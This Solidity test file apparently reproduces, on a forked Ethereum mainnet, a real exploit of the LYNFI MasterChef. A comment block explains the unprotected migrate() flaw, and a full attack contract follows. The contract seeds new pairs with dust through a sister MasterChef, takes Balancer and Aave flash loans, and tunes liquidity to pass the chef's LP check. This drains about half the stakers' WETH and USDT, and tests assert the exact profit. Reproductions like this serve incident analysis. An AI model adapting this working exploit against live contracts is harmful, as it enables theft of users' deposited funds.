// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 0.5309 ETH + 550.04 USDT + 0.1844 UNI (taken out of the stakers' migrated LP)
// Attacker : https://etherscan.io/address/0x33c69dc86dd4c94a4aad694dfee54e9d3012c123
// Attack Contract : https://etherscan.io/address/0xf8cc751b1b37af5d33c7aea5298b29c316f82f66
// Vulnerable Contract : https://etherscan.io/address/0xdf8b5a14e222ce0e3b8b83c4fea40fecd1f8ae2b
// Attack Tx : https://etherscan.io/tx/0xa767b7e1f4be1afef9237d2bd44d0be3b22fdf5d45e99451e558f6b4ba589a53

// @Info
// Vulnerable Contract Code : https://etherscan.io/address/0xdf8b5a14e222ce0e3b8b83c4fea40fecd1f8ae2b#code (MasterChef)
// Its migrator : https://etherscan.io/address/0x0B25B1d194af9D11E6633609781e54Ad27382048#code
// New factory : https://etherscan.io/address/0xD2bDcdc8bCe4Bd45bfC5A3Dfa6543f5767823a73#code
// Sister MasterChef : https://etherscan.io/address/0x334fde531317ef4020bcaa35cf744b9c8316fa21#code
// Sister's migrator (the new factory's migrator()) : https://etherscan.io/address/0x51aaCB3229ed1C5988a6B6e7CEeAe7A7dFC56B25#code

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2136286414719557985
//
// The LYNFI MasterChef is a SushiSwap MasterChef fork whose migrate(pid) has no onlyOwner. It hands the chef's whole
// LP balance of a pool to the migrator, which burns the Uniswap V2 LP and mints LP of the same pair in a new factory,
// and the chef only checks that the LP amount it holds afterwards equals the amount it held before. The new factory's
// pairs did not exist yet, and whoever makes a pair's first mint sets its price. The new factory lets only its own
// migrator() make that first mint, but that migrator belongs to a sister MasterChef whose migrate(pid) is public too
// and whose pools 0 and 1 are the same two Uniswap V2 pairs.
//
// Attack steps (all in one transaction, started with 0.00002 ETH):
//   1. Wrap the ETH and buy a few wei of UNI and USDT.
//   2. For UNI/WETH and WETH/USDT: mint dust LP on Uniswap V2 (2 wei of token1 and the matching token0), send it to
//      the sister MasterChef and call its migrate(). Its migrator creates the pair in the new factory and makes the
//      first mint from the burned dust, which comes back as 1 wei of token1, so token1 is priced at about twice its
//      market price there (679 UNI per WETH against 350, and 0.0013 WETH per USDT against 0.00065).
//   3. Flash borrow 107.85 WETH + 69,308.99 USDT from Balancer and 12,293.42 UNI from Aave V3.
//   4. Add liquidity to each new pair at its skewed price, then call the victim's migrate(1) and migrate(0). The
//      stakers' Uniswap LP is burned at the market price and minted into the skewed pair, where about half of its
//      WETH (pool 1) and half of its USDT (pool 0) counts for nothing and is shared with the other LP holder.
//      The attacker's liquidity is sized so that the LP minted to the chef equals its old LP amount to the wei,
//      which is the only check migrate() makes.
//   5. Burn the attacker's LP, which now pays out more than was put in, buy the UNI for the Aave premium, repay.
// Result of the attack transaction: the chef's pool 1 LP went from 1.170039896752161103 WETH of underlying to
// 0.621038874859668252, its pool 0 LP from 1,108.912349 USDT to 558.872229, and the attacker left with
// 0.530866510445067469 ETH + 550.038086 USDT + 0.184396644988300343 UNI before gas.
//
// Run with --evm-version cancun: the Aave V3 pool's flashLoan reverts with NotActivated under shanghai.
//
// Every amount below is computed from chain state. The only fixed inputs are the attacker's own choices: the starting
// 0.00002 ETH, the 1 and 2 gwei dust buys, the 2 wei dust size, the liquidity multiples 30 and 125, and the 3% margin
// on the last swap. The profit matches the attack transaction to the wei in all three tokens.

interface ILYNFIToken {
    function balanceOf(
        address account
    ) external view returns (uint256);
    // Declared without a return value so the same interface fits USDT, which returns nothing.
    function transfer(
        address to,
        uint256 amount
    ) external;
    function approve(
        address spender,
        uint256 amount
    ) external;
}

interface ILYNFIWETH is ILYNFIToken {
    function deposit() external payable;
    function withdraw(
        uint256 amount
    ) external;
}

interface ILYNFIPair is ILYNFIToken {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function totalSupply() external view returns (uint256);
    function kLast() external view returns (uint256);
    function mint(
        address to
    ) external returns (uint256 liquidity);
    function burn(
        address to
    ) external returns (uint256 amount0, uint256 amount1);
}

interface ILYNFIFactory {
    function getPair(
        address tokenA,
        address tokenB
    ) external view returns (address);
}

interface ILYNFIMasterChef {
    function migrate(
        uint256 pid
    ) external;
}

interface ILYNFIRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface ILYNFIBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

interface ILYNFIAavePool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata interestRateModes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

contract LYNFI_exp is BaseTestWithBalanceLog {
    uint256 blocknumToForkFrom = 26_703_017 - 1;

    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant UNI = 0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984;
    address constant VICTIM_CHEF = 0xDF8b5A14E222ce0E3B8b83c4fEa40fecD1F8Ae2B;
    address constant SISTER_CHEF = 0x334fDe531317EF4020bCAA35Cf744B9c8316FA21;
    address constant NEW_FACTORY = 0xD2bDcdc8bCe4Bd45bfC5A3Dfa6543f5767823a73;
    ILYNFIPair constant UNI_WETH = ILYNFIPair(0xd3d2E2692501A5c9Ca623199D38826e513033a17);
    ILYNFIPair constant WETH_USDT = ILYNFIPair(0x0d4a11d5EEaaC28EC3F61d100daF4d40471f1852);

    function setUp() public {
        vm.createSelectFork("mainnet", blocknumToForkFrom);
        vm.label(WETH, "WETH");
        vm.label(USDT, "USDT");
        vm.label(UNI, "UNI");
        vm.label(VICTIM_CHEF, "LYNFI MasterChef (victim)");
        vm.label(SISTER_CHEF, "Sister MasterChef");
        vm.label(0x0B25B1d194af9D11E6633609781e54Ad27382048, "Victim's Migrator");
        vm.label(0x51aaCB3229ed1C5988a6B6e7CEeAe7A7dFC56B25, "Sister's Migrator");
        vm.label(NEW_FACTORY, "New factory");
        vm.label(address(UNI_WETH), "UniswapV2 UNI/WETH");
        vm.label(address(WETH_USDT), "UniswapV2 WETH/USDT");
        vm.label(0xBA12222222228d8Ba445958a75a0704d566BF2C8, "Balancer Vault");
        vm.label(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2, "Aave V3 Pool");
        fundingTokens = [address(0), USDT, UNI];
    }

    function testExploit() public {
        logMultipleTokenBalances(fundingTokens, address(this), "Attacker before exploit");
        uint256 ethBefore = address(this).balance;
        uint256 usdtBefore = ILYNFIToken(USDT).balanceOf(address(this));
        uint256 uniBefore = ILYNFIToken(UNI).balanceOf(address(this));
        // What the chef's LP (the stakers' deposits) is worth in the Uniswap V2 pairs before the attack.
        (uint256 pool1Uni, uint256 pool1Weth) = _underlying(UNI_WETH);
        (uint256 pool0Weth, uint256 pool0Usdt) = _underlying(WETH_USDT);

        LYNFIAttack attack = new LYNFIAttack();
        vm.label(address(attack), "LYNFIAttack");
        // The attacker's deployment carried 0.00002 ETH; the test pays it from its default balance.
        attack.attack{value: 0.000_02 ether}();

        logMultipleTokenBalances(fundingTokens, address(this), "Attacker after exploit");
        uint256 ethProfit = address(this).balance - ethBefore;
        uint256 usdtProfit = ILYNFIToken(USDT).balanceOf(address(this)) - usdtBefore;
        uint256 uniProfit = ILYNFIToken(UNI).balanceOf(address(this)) - uniBefore;
        emit log_named_decimal_uint("Attacker ETH profit", ethProfit, 18);
        emit log_named_decimal_uint("Attacker USDT profit", usdtProfit, 6);
        emit log_named_decimal_uint("Attacker UNI profit", uniProfit, 18);

        // The same LP amounts now sit in the new factory's pairs.
        (uint256 pool1UniAfter, uint256 pool1WethAfter) =
            _underlying(ILYNFIPair(ILYNFIFactory(NEW_FACTORY).getPair(UNI, WETH)));
        (uint256 pool0WethAfter, uint256 pool0UsdtAfter) =
            _underlying(ILYNFIPair(ILYNFIFactory(NEW_FACTORY).getPair(WETH, USDT)));
        emit log_named_decimal_uint("Pool 1 stakers' WETH before", pool1Weth, 18);
        emit log_named_decimal_uint("Pool 1 stakers' WETH after ", pool1WethAfter, 18);
        emit log_named_decimal_uint("Pool 1 stakers' UNI before", pool1Uni, 18);
        emit log_named_decimal_uint("Pool 1 stakers' UNI after ", pool1UniAfter, 18);
        emit log_named_decimal_uint("Pool 0 stakers' USDT before", pool0Usdt, 6);
        emit log_named_decimal_uint("Pool 0 stakers' USDT after ", pool0UsdtAfter, 6);
        emit log_named_decimal_uint("Pool 0 stakers' WETH before", pool0Weth, 18);
        emit log_named_decimal_uint("Pool 0 stakers' WETH after ", pool0WethAfter, 18);

        // Same figures as the attack transaction: 0.530886510445067469 ETH sent to the attacker minus the 0.00002 ETH
        // it started with, and the USDT and UNI transfers to the attacker.
        assertEq(ethProfit, 530_866_510_445_067_469, "ETH profit differs from the attack transaction");
        assertEq(usdtProfit, 550_038_086, "USDT profit differs from the attack transaction");
        assertEq(uniProfit, 184_396_644_988_300_343, "UNI profit differs from the attack transaction");
        assertEq(pool1WethAfter, 621_038_874_859_668_252, "pool 1 WETH after");
        assertEq(pool0UsdtAfter, 558_872_229, "pool 0 USDT after");
    }

    // Token amounts that the victim chef's LP balance of `pair` redeems for.
    function _underlying(
        ILYNFIPair pair
    ) internal view returns (uint256 amount0, uint256 amount1) {
        uint256 lp = pair.balanceOf(VICTIM_CHEF);
        uint256 supply = pair.totalSupply();
        amount0 = lp * ILYNFIToken(pair.token0()).balanceOf(address(pair)) / supply;
        amount1 = lp * ILYNFIToken(pair.token1()).balanceOf(address(pair)) / supply;
    }

    receive() external payable {}
}

contract LYNFIAttack {
    ILYNFIWETH constant WETH = ILYNFIWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    ILYNFIToken constant USDT = ILYNFIToken(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    ILYNFIToken constant UNI = ILYNFIToken(0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984);
    ILYNFIPair constant UNI_WETH = ILYNFIPair(0xd3d2E2692501A5c9Ca623199D38826e513033a17); // pool 1, token0 = UNI
    ILYNFIPair constant WETH_USDT = ILYNFIPair(0x0d4a11d5EEaaC28EC3F61d100daF4d40471f1852); // pool 0, token0 = WETH
    ILYNFIMasterChef constant VICTIM_CHEF = ILYNFIMasterChef(0xDF8b5A14E222ce0E3B8b83c4fEa40fecD1F8Ae2B);
    ILYNFIMasterChef constant SISTER_CHEF = ILYNFIMasterChef(0x334fDe531317EF4020bCAA35Cf744B9c8316FA21);
    ILYNFIFactory constant NEW_FACTORY = ILYNFIFactory(0xD2bDcdc8bCe4Bd45bfC5A3Dfa6543f5767823a73);
    ILYNFIRouter constant ROUTER = ILYNFIRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    ILYNFIBalancerVault constant BALANCER = ILYNFIBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    ILYNFIAavePool constant AAVE = ILYNFIAavePool(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);

    // The attacker's liquidity in each new pair, as a multiple of the chef's LP amount. The larger the multiple, the
    // finer the steps in which the LP minted to the chef can be tuned to hit its old LP amount exactly.
    uint256 constant UNI_WETH_MULTIPLE = 30;
    uint256 constant WETH_USDT_MULTIPLE = 125;

    ILYNFIPair newUniWeth;
    ILYNFIPair newWethUsdt;
    // Liquidity to add to each new pair before the victim's migrate().
    uint256 uniIn;
    uint256 wethInUniPair;
    uint256 wethIn;
    uint256 usdtIn;

    function attack() external payable {
        // Step 1: dust of all three tokens.
        WETH.deposit{value: msg.value}();
        WETH.approve(address(ROUTER), type(uint256).max);
        _swap(address(WETH), address(UNI), 1 gwei, 0);
        _swap(address(WETH), address(USDT), 2 gwei, 0);

        // Step 2: create both pairs in the new factory through the sister MasterChef, at a price of our choosing.
        newUniWeth = _seedNewPair(UNI_WETH, 1);
        newWethUsdt = _seedNewPair(WETH_USDT, 0);

        // Steps 3-5.
        (uniIn, wethInUniPair) = _liquidityFor(UNI_WETH, newUniWeth, UNI_WETH_MULTIPLE);
        (wethIn, usdtIn) = _liquidityFor(WETH_USDT, newWethUsdt, WETH_USDT_MULTIPLE);
        address[] memory tokens = new address[](2);
        uint256[] memory amounts = new uint256[](2);
        tokens[0] = address(WETH);
        tokens[1] = address(USDT);
        amounts[0] = wethInUniPair + wethIn;
        amounts[1] = usdtIn;
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        // Send everything to the caller, as the attacker's contract did.
        // Only the unwrapped WETH is sent: the address this contract is deployed at in a default forge test already
        // holds 0.000577 ETH on mainnet, which is not part of the attack.
        uint256 wethOut = WETH.balanceOf(address(this));
        WETH.withdraw(wethOut);
        UNI.transfer(msg.sender, UNI.balanceOf(address(this)));
        USDT.transfer(msg.sender, USDT.balanceOf(address(this)));
        (bool ok,) = msg.sender.call{value: wethOut}("");
        require(ok, "ETH transfer failed");
    }

    // Balancer V2 flash loan callback (no fee): borrow the UNI from Aave on top, then repay Balancer.
    function receiveFlashLoan(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata,
        bytes calldata
    ) external {
        require(msg.sender == address(BALANCER), "only Balancer");
        address[] memory assets = new address[](1);
        uint256[] memory loan = new uint256[](1);
        assets[0] = address(UNI);
        loan[0] = uniIn;
        AAVE.flashLoan(address(this), assets, loan, new uint256[](1), address(this), "", 0);
        WETH.transfer(address(BALANCER), amounts[0]);
        USDT.transfer(address(BALANCER), amounts[1]);
    }

    // Aave V3 flash loan callback.
    function executeOperation(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == address(AAVE), "only Aave");

        // Step 4 and 5 for pool 1 (UNI/WETH), then pool 0 (WETH/USDT).
        _migrateVictimInto(newUniWeth, 1, UNI, uniIn, WETH, wethInUniPair);
        _migrateVictimInto(newWethUsdt, 0, WETH, wethIn, USDT, usdtIn);

        // The UNI that came back covers the loan but not Aave's 0.05% premium: buy the difference with a 3% margin.
        uint256 owed = amounts[0] + premiums[0];
        uint256 missing = owed - UNI.balanceOf(address(this));
        (uint256 reserveUni, uint256 reserveWeth,) = UNI_WETH.getReserves();
        uint256 wethForMissing = reserveWeth * missing * 1000 / ((reserveUni - missing) * 997) + 1;
        _swap(address(WETH), address(UNI), (wethForMissing * 103 + 99) / 100, missing);
        UNI.approve(address(AAVE), owed);
        return true;
    }

    // Mints dust LP of a Uniswap V2 pair and has the sister MasterChef migrate it, which creates the pair in the new
    // factory and makes its first mint. The dust is 2 wei of token1 plus the least token0 that mints the same LP;
    // burning it returns only 1 wei of token1, so the new pair starts with token1 at about twice its market price.
    function _seedNewPair(
        ILYNFIPair oldPair,
        uint256 sisterPid
    ) internal returns (ILYNFIPair newPair) {
        (uint256 reserve0, uint256 reserve1,) = oldPair.getReserves();
        // The pair's mint first mints the protocol fee, so the supply it divides by is already larger.
        uint256 supply = oldPair.totalSupply();
        uint256 rootK = _sqrt(reserve0 * reserve1);
        uint256 rootKLast = _sqrt(oldPair.kLast());
        if (rootK > rootKLast) supply += supply * (rootK - rootKLast) / (rootK * 5 + rootKLast);

        uint256 liquidity = 2 * supply / reserve1;
        ILYNFIToken(oldPair.token0()).transfer(address(oldPair), (liquidity * reserve0 + supply - 1) / supply);
        ILYNFIToken(oldPair.token1()).transfer(address(oldPair), 2);
        oldPair.transfer(address(SISTER_CHEF), oldPair.mint(address(this)));
        SISTER_CHEF.migrate(sisterPid);
        newPair = ILYNFIPair(NEW_FACTORY.getPair(oldPair.token0(), oldPair.token1()));
    }

    // Liquidity to add to `newPair` so that the victim's migration mints exactly the LP amount the chef holds now.
    // The chef's LP will be burned for (victim0, victim1) and minted as min(victim0 / reserve0, victim1 / reserve1)
    // of the new pair's supply. token1 is overpriced there, so the token0 share is the smaller one.
    function _liquidityFor(
        ILYNFIPair oldPair,
        ILYNFIPair newPair,
        uint256 multiple
    ) internal view returns (uint256 amount0, uint256 amount1) {
        uint256 victimLp = oldPair.balanceOf(address(VICTIM_CHEF));
        (uint256 oldReserve0,,) = oldPair.getReserves();
        uint256 victim0 = victimLp * oldReserve0 / oldPair.totalSupply();

        (uint256 reserve0, uint256 reserve1,) = newPair.getReserves();
        uint256 supply = newPair.totalSupply();
        // token1 so that the supply after our mint is `multiple` times the chef's LP (rounded down).
        amount1 = (multiple * victimLp - supply) * reserve1 / supply;
        uint256 supplyAfter = supply + amount1 * supply / reserve1;
        // The least token0 for which victim0 * supplyAfter / (reserve0 + amount0) rounds down to victimLp.
        amount0 = victim0 * supplyAfter / (victimLp + 1) + 1 - reserve0;
    }

    function _migrateVictimInto(
        ILYNFIPair newPair,
        uint256 pid,
        ILYNFIToken token0,
        uint256 amount0,
        ILYNFIToken token1,
        uint256 amount1
    ) internal {
        token0.transfer(address(newPair), amount0);
        token1.transfer(address(newPair), amount1);
        uint256 liquidity = newPair.mint(address(this));
        VICTIM_CHEF.migrate(pid); // public: reverts unless the chef ends up with exactly its old LP amount
        newPair.transfer(address(newPair), liquidity);
        newPair.burn(address(this));
    }

    function _swap(
        address from,
        address to,
        uint256 amountIn,
        uint256 minOut
    ) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokens(amountIn, minOut, path, address(this), block.timestamp);
    }

    // Same integer square root as UniswapV2's Math.sqrt.
    function _sqrt(
        uint256 y
    ) internal pure returns (uint256 z) {
        if (y > 3) {
            z = y;
            uint256 x = y / 2 + 1;
            while (x < z) {
                z = x;
                x = (y / x + x) / 2;
            }
        } else if (y != 0) {
            z = 1;
        }
    }

    receive() external payable {}
}
